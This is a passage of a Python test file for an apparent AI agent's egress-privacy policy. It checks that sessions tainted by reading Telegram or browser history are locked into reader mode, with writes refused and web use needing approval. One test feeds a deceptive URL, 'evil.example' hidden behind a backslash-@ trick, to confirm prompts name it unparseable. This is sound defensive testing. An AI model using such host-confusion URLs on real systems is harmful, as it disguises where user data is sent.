    assert decision.approve and "Telegram" in decision.message
    # Plaintext writes stay refused for a tainted session.
    assert not _ask("write_file", {"path": "/tmp/x", "content": "y"}, "ask-tainted").allow
    strict = egress.EgressPolicy(level="ask", lockdown_after_private_data=True)
    assert not egress.decide("web_search", {"query": "x"}, "ask-tainted", strict).allow


def test_pre_tool_call_returns_an_approval_directive(monkeypatch):
    from hermes_mordred.privacy_check import hooks

    monkeypatch.setattr(egress, "load_policy", lambda *a, **k: egress.EgressPolicy(level="ask"))
    state = SimpleNamespace(audit=None)
    monkeypatch.setattr(hooks, "safe_audit_append", lambda *a, **k: None)
    directive = hooks._check_tool_egress(state, "web_extract", {"args": {"urls": ["https://example.com"]}})
    assert directive["action"] == "approve" and "example.com" in directive["message"]
    assert directive["rule_key"].startswith("mordred.egress:web_extract")


@pytest.mark.parametrize("tool", ["mordred_browser_history", "mordred_browser_history_episode"])
@pytest.mark.parametrize("level", ["ask", "search", "lockdown", "blocklist"])
def test_browser_history_tools_are_allowed_at_every_level_and_taint(tool: str, level: str) -> None:
    session = f"history-{tool}-{level}"
    egress.mark_tainted(f"{session}-already")
    for target in (session, f"{session}-already"):  # a tainted session may still read the history
        decision = egress.decide(tool, {"query": "invoice"}, target, egress.EgressPolicy(level=level))
        assert decision.allow and not decision.approve
        assert decision.taints
    assert {"mordred_browser_history", "mordred_browser_history_episode"} <= egress.TAINT_SOURCES
    assert not egress.LOCAL_TOOLS & egress.BROWSER_HISTORY_TOOLS


def test_browser_history_tool_taints_through_the_bridge_and_then_locks_the_session(monkeypatch) -> None:
    from hermes_mordred.privacy_check import hooks

    policy = egress.EgressPolicy(level="search")
    monkeypatch.setattr(egress, "load_policy", lambda *a, **k: policy)
    monkeypatch.setattr(hooks, "safe_audit_append", lambda *a, **k: None)
    state = SimpleNamespace(audit=None)
    bridged = {"calls": [{"name": "mordred_browser_history_episode", "arguments": {"episode_id": "e1"}}]}
    assert egress.decide("tool_call", bridged, "history-bridge", policy).taints

    call = {"args": {"query": "invoice"}, "session_id": "history-hook"}
    assert hooks._check_tool_egress(state, "mordred_browser_history", call) is None
    assert egress.is_tainted("history-hook")
    # The session is in reader mode like after a Telegram read: no plaintext persist tools, egress locked down.
    for tool, args in (("memory", {}), ("write_file", {"path": "/tmp/x"}), ("web_search", {"query": "x"})):
        assert not egress.decide(tool, args, "history-hook", policy).allow
    # ...and `taint: false` does not lift reader mode: actions stay refused, web use asks.
    untainted = egress.EgressPolicy(level="search", taint=False)
    assert egress.decide("memory", {}, "history-hook", untainted).reason == "egress.reader_locked"
    web = egress.decide("web_search", {"query": "x"}, "history-hook", untainted)
    assert web.approve and web.reason == "egress.reader_web"


def test_reader_web_never_shows_a_raw_url_or_an_ambiguous_host():
    policy = egress.EgressPolicy()
    refused = egress._reader_web("desktop_preview", {"action": "open", "url": _BACKSLASH_URL}, policy)
    assert not refused.approve and "(unparseable URL)" in refused.message
    # A URL with no host used to be shown raw in the prompt; it is named unparseable.
    asked = egress._reader_web("web_extract", {"url": "http:///secret-path?token=abc"}, policy)
    assert asked.approve and f"({egress._UNPARSEABLE})" in asked.message
    assert egress._prompt_host("http://evil.example\\@localhost/x") == egress._UNPARSEABLE
